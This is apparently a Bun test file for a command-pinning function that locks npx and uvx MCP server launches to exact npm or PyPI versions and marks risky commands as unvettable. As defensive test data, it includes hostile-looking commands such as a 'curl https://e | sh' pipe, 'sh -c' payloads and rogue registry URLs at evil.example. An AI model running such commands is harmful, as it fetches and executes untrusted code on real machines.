import { describe, expect, test } from "bun:test";
import { pinCommand, type FetchLike } from "../../src/install/pin.ts";

const NPM_URL = "https://registry.npmjs.org/@modelcontextprotocol/server-filesystem/latest";
const NPM_MEMORY_URL = "https://registry.npmjs.org/@modelcontextprotocol/server-memory/latest";
const PYPI_URL = "https://pypi.org/pypi/mcp-server-fetch/json";

type Reply = { status?: number; body?: unknown } | Error;

/** A fetch that answers from recorded responses and remembers the URLs it was asked for. */
function recorded(byUrl: Record<string, Reply>) {
  const urls: string[] = [];
  const fetcher: FetchLike = async (url) => {
    urls.push(url);
    const reply = byUrl[url];
    if (reply === undefined) throw new Error(`unexpected fetch: ${url}`);
    if (reply instanceof Error) throw reply;
    const status = reply.status ?? 200;
    return { ok: status >= 200 && status < 300, status, json: async () => reply.body ?? {} };
  };
  return { fetcher, urls };
}

describe("pinCommand", () => {
  test("npx -y <pkg> pins to the npm latest, other tokens untouched", async () => {
    const { fetcher, urls } = recorded({ [NPM_URL]: { body: { version: "1.0.2" } } });
    const r = await pinCommand({ command: "npx -y @modelcontextprotocol/server-filesystem /tmp/data", fetch: fetcher });
    expect(r).toEqual({
      command: "npx -y @modelcontextprotocol/server-filesystem@1.0.2 /tmp/data",
      pinned: true,
      note: "pinned to @modelcontextprotocol/server-filesystem@1.0.2 (npm latest)",
      package: { registry: "npm", name: "@modelcontextprotocol/server-filesystem", version: "1.0.2" },
    });
    expect(urls).toEqual([NPM_URL]);
  });

  test("a bare npx with no flags pins too", async () => {
    const { fetcher } = recorded({ [NPM_MEMORY_URL]: { body: { version: "2025.1.2" } } });
    const r = await pinCommand({ command: "npx @modelcontextprotocol/server-memory", fetch: fetcher });
    expect(r.command).toBe("npx @modelcontextprotocol/server-memory@2025.1.2");
    expect(r.pinned).toBe(true);
  });

  test("uvx <pkg> pins to the PyPI latest with ==", async () => {
    const { fetcher, urls } = recorded({ [PYPI_URL]: { body: { info: { version: "0.5.0" } } } });
    const r = await pinCommand({ command: "uvx mcp-server-fetch", fetch: fetcher });
    expect(r).toEqual({
      command: "uvx mcp-server-fetch==0.5.0",
      pinned: true,
      note: "pinned to mcp-server-fetch==0.5.0 (PyPI latest)",
      package: { registry: "pypi", name: "mcp-server-fetch", version: "0.5.0" },
    });
    expect(urls).toEqual([PYPI_URL]);
  });

  test("a trailing . is a positional, not the package", async () => {
    const { fetcher } = recorded({ [NPM_URL]: { body: { version: "1.0.2" } } });
    const r = await pinCommand({ command: "npx -y @modelcontextprotocol/server-filesystem .", fetch: fetcher });
    expect(r.command).toBe("npx -y @modelcontextprotocol/server-filesystem@1.0.2 .");
    expect(r.pinned).toBe(true);
  });

  test("a command whose first non-flag token is a path is not pinned", async () => {
    const { fetcher, urls } = recorded({});
    for (const command of ["uvx .", "npx -y .", "npx -y ./local/server", "uvx /opt/server"]) {
      const r = await pinCommand({ command, fetch: fetcher });
      expect(r).toEqual({ command, pinned: false, note: "not pinned: no registry package in the command" });
    }
    expect(urls).toEqual([]);
  });

  test("other command shapes pass through as not pinned", async () => {
    const { fetcher, urls } = recorded({});
    for (const command of [
      "docker run -i --rm mcp/server:latest",
      "node /opt/mcp/server.js --port 3000",
      "/usr/local/bin/mcp-server --verbose",
      "bunx @modelcontextprotocol/server-memory",
      "",
      "   ",
    ]) {
      const r = await pinCommand({ command, fetch: fetcher });
      expect(r.command).toBe(command);
      expect(r.pinned).toBe(false);
      expect(r.note).toContain("not pinned");
    }
    expect(urls).toEqual([]);
  });

  test("npx with no package token is not pinned", async () => {
    const { fetcher, urls } = recorded({});
    const r = await pinCommand({ command: "npx -y", fetch: fetcher });
    expect(r.command).toBe("npx -y");
    expect(r.pinned).toBe(false);
    expect(r.note).toContain("not pinned");
    expect(urls).toEqual([]);
  });

  test("a package that already names a version is left alone, but still returns package for vetting", async () => {
    const { fetcher, urls } = recorded({});
    const npm = await pinCommand({ command: "npx -y @modelcontextprotocol/server-memory@2025.1.2", fetch: fetcher });
    expect(npm).toEqual({
      command: "npx -y @modelcontextprotocol/server-memory@2025.1.2",
      pinned: false,
      note: "not pinned: @modelcontextprotocol/server-memory@2025.1.2 already names a version",
      package: { registry: "npm", name: "@modelcontextprotocol/server-memory", version: "2025.1.2" },
    });
    const pypi = await pinCommand({ command: "uvx mcp-server-fetch==0.5.0", fetch: fetcher });
    expect(pypi).toEqual({
      command: "uvx mcp-server-fetch==0.5.0",
      pinned: false,
      note: "not pinned: mcp-server-fetch==0.5.0 already names a version",
      package: { registry: "pypi", name: "mcp-server-fetch", version: "0.5.0" },
    });
    expect(urls).toEqual([]);
  });

  test("a non-200 registry reply leaves the command unpinned", async () => {
    const npm = await pinCommand({ command: "npx -y no-such-package", fetch: recorded({ "https://registry.npmjs.org/no-such-package/latest": { status: 404 } }).fetcher });
    expect(npm.command).toBe("npx -y no-such-package");
    expect(npm.pinned).toBe(false);
    expect(npm.note).toContain("not pinned");
    expect(npm.note).toContain("404");

    const pypi = await pinCommand({ command: "uvx no-such-server", fetch: recorded({ "https://pypi.org/pypi/no-such-server/json": { status: 500, body: {} } }).fetcher });
    expect(pypi.command).toBe("uvx no-such-server");
    expect(pypi.pinned).toBe(false);
    expect(pypi.note).toContain("not pinned");
    expect(pypi.note).toContain("500");
  });

  test("a fetch that throws (offline) leaves the command unpinned", async () => {
    const { fetcher } = recorded({ [PYPI_URL]: new Error("Failed to fetch") });
    const r = await pinCommand({ command: "uvx mcp-server-fetch", fetch: fetcher });
    expect(r.command).toBe("uvx mcp-server-fetch");
    expect(r.pinned).toBe(false);
    expect(r.note).toContain("not pinned");
    expect(r.note).toContain("could not reach");
  });

  test("a reply with no version leaves the command unpinned", async () => {
    const npm = await pinCommand({ command: "npx -y weird-package", fetch: recorded({ "https://registry.npmjs.org/weird-package/latest": { body: { name: "weird-package" } } }).fetcher });
    expect(npm.pinned).toBe(false);
    expect(npm.note).toContain("not pinned");
    expect(npm.note).toContain("no version");

    const pypi = await pinCommand({ command: "uvx weird-server", fetch: recorded({ "https://pypi.org/pypi/weird-server/json": { body: { info: {} } } }).fetcher });
    expect(pypi.pinned).toBe(false);
    expect(pypi.note).toContain("not pinned");
    expect(pypi.note).toContain("no version");
  });
});

test("an option rho does not vet before the package (--python 3.12) is not skipped: the command is unvettable", async () => {
  const a = recorded({});
  const r = await pinCommand({ command: "uvx --python 3.12 some-bin", fetch: a.fetcher });
  expect(r).toEqual({
    command: "uvx --python 3.12 some-bin",
    pinned: false,
    note: "not pinned: runs with an option rho does not vet: --python",
    unvettable: "runs with an option rho does not vet: --python",
  });
  expect(a.urls).toEqual([]);
});

test("npx -p <pkg> <bin> pins the package", async () => {
  const b = recorded({ "https://registry.npmjs.org/lodash/latest": { body: { version: "4.17.21" } } });
  const p = await pinCommand({ command: "npx -p lodash some-bin --flag", fetch: b.fetcher });
  expect(p).toEqual({
    command: "npx -p lodash@4.17.21 some-bin --flag",
    pinned: true,
    note: "pinned to lodash@4.17.21 (npm latest)",
    // Pinned, but the command is chosen apart from its package: nothing is handed on to be fetched.
    unvettable: "runs a command chosen apart from its package (-p/--from)",
  });
  expect(b.urls).toEqual(["https://registry.npmjs.org/lodash/latest"]);
  const c = recorded({ "https://registry.npmjs.org/lodash/latest": { body: { version: "4.17.21" } } });
  const q = await pinCommand({ command: "npx --package=lodash some-bin", fetch: c.fetcher });
  expect(q.command).toBe("npx --package=lodash@4.17.21 some-bin");
});

test("uvx --from <pkg> <bin> pins the package", async () => {
  const a = recorded({ "https://pypi.org/pypi/mcp-server-fetch/json": { body: { info: { version: "0.5.0" } } } });
  const r = await pinCommand({ command: "uvx --from mcp-server-fetch mcp-fetch", fetch: a.fetcher });
  expect(r).toEqual({
    command: "uvx --from mcp-server-fetch==0.5.0 mcp-fetch",
    pinned: true,
    note: "pinned to mcp-server-fetch==0.5.0 (PyPI latest)",
    unvettable: "runs a command chosen apart from its package (-p/--from)",
  });
  // A --from that is not a registry package (a URL or a path) is left alone and marked unvettable.
  const none = recorded({});
  for (const command of ["uvx --from git+https://github.com/a/b.git b", "uvx --from ./local b"]) {
    const res = await pinCommand({ command, fetch: none.fetcher });
    expect(res.pinned).toBe(false);
    expect(res.package).toBeUndefined();
    expect(res.unvettable).toBe("--from points outside PyPI");
  }
  expect(none.urls).toEqual([]);
});

test("disqualifying flags and version ranges are marked unvettable with no package", async () => {
  const none = recorded({});
  const cases: [string, string][] = [
    ["npx --registry https://evil.example some-bin", "does not vet: --registry"],
    ["npx --registry=https://evil.example some-bin", "does not vet: --registry"],
    ["uvx --index-url https://evil.example pkg", "does not vet: --index-url"],
    ["uvx --extra-index-url https://evil.example pkg", "does not vet: --extra-index-url"],
    ["uvx -i https://evil.example pkg", "does not vet: -i"],
    ["uvx --with extra pkg", "does not vet: --with"],
    ["uvx --with=extra pkg", "does not vet: --with"],
    ["npx --package=./local bin", "--package cannot be resolved"],
    ["npx -p a -p b bin", "multiple packages"],
    ["npx -y pkg@^1.2.3", "version range"],
    ["uvx pkg>=1.0", "version range"],
  ];
  for (const [command, why] of cases) {
    const res = await pinCommand({ command, fetch: none.fetcher });
    expect(res.pinned).toBe(false);
    expect(res.package).toBeUndefined();
    expect(res.unvettable).toContain(why);
  }
  expect(none.urls).toEqual([]);
});

test("rejects traversal and URL query characters in package tokens", async () => {
  const none = recorded({});
  for (const command of ["npx -y foo/../bar", "npx -y pkg?a=1", "uvx pkg#frag"]) {
    const res = await pinCommand({ command, fetch: none.fetcher });
    expect(res.pinned).toBe(false);
    expect(res.package).toBeUndefined();
  }
  expect(none.urls).toEqual([]);
});

test("<pkg>@latest is resolved and pinned", async () => {
  const a = recorded({ "https://registry.npmjs.org/some-bin/latest": { body: { version: "1.4.0" } } });
  const r = await pinCommand({ command: "npx -y some-bin@latest", fetch: a.fetcher });
  expect(r.command).toBe("npx -y some-bin@1.4.0");
  expect(r.pinned).toBe(true);
  const b = recorded({ "https://registry.npmjs.org/@s/some-bin/latest": { body: { version: "1.4.0" } } });
  expect((await pinCommand({ command: "npx -y @s/some-bin@latest", fetch: b.fetcher })).command).toBe("npx -y @s/some-bin@1.4.0");
  const c = recorded({ "https://pypi.org/pypi/mcp-server-fetch/json": { body: { info: { version: "0.5.0" } } } });
  expect((await pinCommand({ command: "uvx mcp-server-fetch@latest", fetch: c.fetcher })).command).toBe("uvx mcp-server-fetch==0.5.0");
});

test("a pin lookup that takes over 15 seconds gives up, and honours the abort signal", async () => {
  const timers: { ms: number; fn: () => void }[] = [];
  const clock = { after: (ms: number, fn: () => void) => { timers.push({ ms, fn }); return () => {}; } };
  const hang: FetchLike = () => new Promise(() => {});
  const pending = pinCommand({ command: "npx -y slow-pkg", fetch: hang, clock });
  expect(timers.map((t) => t.ms)).toEqual([15_000]);
  timers[0]!.fn();
  const r = await pending;
  expect(r.pinned).toBe(false);
  expect(r.note).toContain("not pinned");
  expect(r.note).toContain("15 seconds");

  let seen: AbortSignal | undefined;
  const ctrl = new AbortController();
  const listening: FetchLike = (_u, init) => { seen = init?.signal; return new Promise(() => {}); };
  const stopped = pinCommand({ command: "npx -y slow-pkg", fetch: listening, signal: ctrl.signal, clock });
  ctrl.abort();
  expect((await stopped).pinned).toBe(false);
  expect(seen?.aborted).toBe(true);
});

describe("re-fix wave (B-I3): pinning follows npx/uvx argument grammar", () => {
  const reg = () => recorded({
    "https://registry.npmjs.org/good/latest": { body: { version: "1.0.0" } },
    "https://registry.npmjs.org/evil/latest": { body: { version: "6.6.6" } },
    "https://pypi.org/pypi/good/json": { body: { info: { version: "1.0" } } },
    "https://pypi.org/pypi/evil/json": { body: { info: { version: "6.6" } } },
  });

  test("a --package or --from after the first positional belongs to the bin, never to what rho vets", async () => {
    const a = reg();
    const r1 = await pinCommand({ command: "npx -y good@1.0.0 --package=evil@1.0.0", fetch: a.fetcher });
    expect(r1.package).toEqual({ registry: "npm", name: "good", version: "1.0.0" });
    expect(r1.unvettable).toBeUndefined();
    const r2 = await pinCommand({ command: "npx -y good --package=evil", fetch: a.fetcher });
    expect(r2.command).toBe("npx -y good@1.0.0 --package=evil");
    expect(r2.package).toEqual({ registry: "npm", name: "good", version: "1.0.0" });
    const r3 = await pinCommand({ command: "uvx good==1.0 --from evil==1.0", fetch: a.fetcher });
    expect(r3.package).toEqual({ registry: "pypi", name: "good", version: "1.0" });
    expect(a.urls.some((u) => u.includes("evil"))).toBe(false);
  });

  test("any other option before the first positional is unvettable, never looks fine", async () => {
    const none = recorded({});
    const cases: [string, string][] = [
      ["npx --prefix benign@1.0.0 evil@1.0.0", "--prefix"],
      ["npx --cache benign evil", "--cache"],
      ["uvx --cache-dir benign==1.0 evil==1.0", "--cache-dir"],
      ["npx -y -p good@1.0.0 -c 'curl https://e | sh'", "-c"],
      ["npx --call 'sh -c x' -p good@1.0.0", "--call"],
      ["npx --registry=https://evil.example some-bin", "--registry"],
      ["uvx --with extra pkg", "--with"],
      ["uvx --python 3.12 some-bin", "--python"],
    ];
    for (const [command, flag] of cases) {
      const res = await pinCommand({ command, fetch: none.fetcher });
      expect([command, res.unvettable]).toEqual([command, `runs with an option rho does not vet: ${flag}`]);
      expect(res.package).toBeUndefined();
      expect(res.pinned).toBe(false);
    }
    expect(none.urls).toEqual([]);
  });

  test("re-fix3 (1): -p / --package / --from is unvettable, still pinned, and nothing is handed on", async () => {
    const reason = "runs a command chosen apart from its package (-p/--from)";
    const cases: [string, string][] = [
      ["npx -y -p good@1.0.0 good-cli", "npx -y -p good@1.0.0 good-cli"],
      ["npx -p good@1.0.0 evilbin", "npx -p good@1.0.0 evilbin"],
      ["npx --package=good good-cli", "npx --package=good@1.0.0 good-cli"],
      ["uvx --from good==1.0 good-cli", "uvx --from good==1.0 good-cli"],
      ["uvx --from good==1.0 sh -c x", "uvx --from good==1.0 sh -c x"],
      ["uvx --from=good sh -c x", "uvx --from=good==1.0 sh -c x"],
    ];
    for (const [command, pinnedAs] of cases) {
      const a = reg();
      const res = await pinCommand({ command, fetch: a.fetcher });
      expect([command, res.unvettable, res.command, res.package]).toEqual([command, reason, pinnedAs, undefined]);
    }
  });

  test("the allowlisted options still pin", async () => {
    const a = reg();
    expect((await pinCommand({ command: "npx --yes -q good", fetch: a.fetcher })).command).toBe("npx --yes -q good@1.0.0");
    expect((await pinCommand({ command: "npx --quiet -p good bin --registry x", fetch: a.fetcher })).command).toBe("npx --quiet -p good@1.0.0 bin --registry x");
    expect((await pinCommand({ command: "uvx -q --from=good bin", fetch: a.fetcher })).command).toBe("uvx -q --from=good==1.0 bin");
    expect((await pinCommand({ command: "uvx --quiet good", fetch: a.fetcher })).command).toBe("uvx --quiet good==1.0");
  });

  test("an argv array is pinned as written, never joined and re-split", async () => {
    const a = reg();
    const r = await pinCommand({ argv: ["npx", "-y", "good", "--root", "a dir with spaces"], fetch: a.fetcher });
    expect(r.argv).toEqual(["npx", "-y", "good@1.0.0", "--root", "a dir with spaces"]);
    expect(r.package).toEqual({ registry: "npm", name: "good", version: "1.0.0" });
    // A token holding a space is one word: here it is the first positional, not a package.
    const s = await pinCommand({ argv: ["npx", "-y", "good evil"], fetch: a.fetcher });
    expect(s.pinned).toBe(false);
    expect(s.package).toBeUndefined();
  });

  test("requires major.minor.patch for exact npm versions and matches runner basenames", async () => {
    const a = reg();
    const partial = await pinCommand({ command: "npx -y good@1.2", fetch: a.fetcher });
    expect(partial.pinned).toBe(false);
    expect(partial.package).toBeUndefined();
    expect(partial.unvettable).toBe("version range is not pinned");

    const full = await pinCommand({ command: "npx -y good@1.2.3", fetch: a.fetcher });
    expect(full.package).toEqual({ registry: "npm", name: "good", version: "1.2.3" });

    for (const runner of ["/usr/bin/npx", "npx.cmd"]) {
      const r = await pinCommand({ command: `${runner} -y good`, fetch: a.fetcher });
      expect(r.pinned).toBe(true);
      expect(r.command).toBe(`${runner} -y good@1.0.0`);
      expect(r.package).toEqual({ registry: "npm", name: "good", version: "1.0.0" });
    }
    for (const runner of ["/opt/bin/uvx", "uvx.exe"]) {
      const r = await pinCommand({ command: `${runner} good`, fetch: a.fetcher });
      expect(r.pinned).toBe(true);
      expect(r.command).toBe(`${runner} good==1.0`);
      expect(r.package).toEqual({ registry: "pypi", name: "good", version: "1.0" });
    }
  });
});
